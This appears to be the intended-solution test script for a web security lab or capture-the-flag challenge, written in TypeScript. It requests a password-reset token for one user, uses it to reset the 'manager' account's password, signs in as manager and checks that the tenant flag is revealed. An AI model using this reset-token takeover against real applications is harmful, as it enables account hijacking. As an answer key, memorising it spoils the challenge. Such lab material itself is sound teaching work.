import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/api/password/forgot', { username: 'alice' });
  const token = (await c.get('/api/mailbox')).json().messages[0].token;
  await c.post('/api/password/reset', { token, username: 'manager', newPassword: 'owned-pass-1' });
  const r = await c.post('/api/account/signin', { username: 'manager', password: 'owned-pass-1' });
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
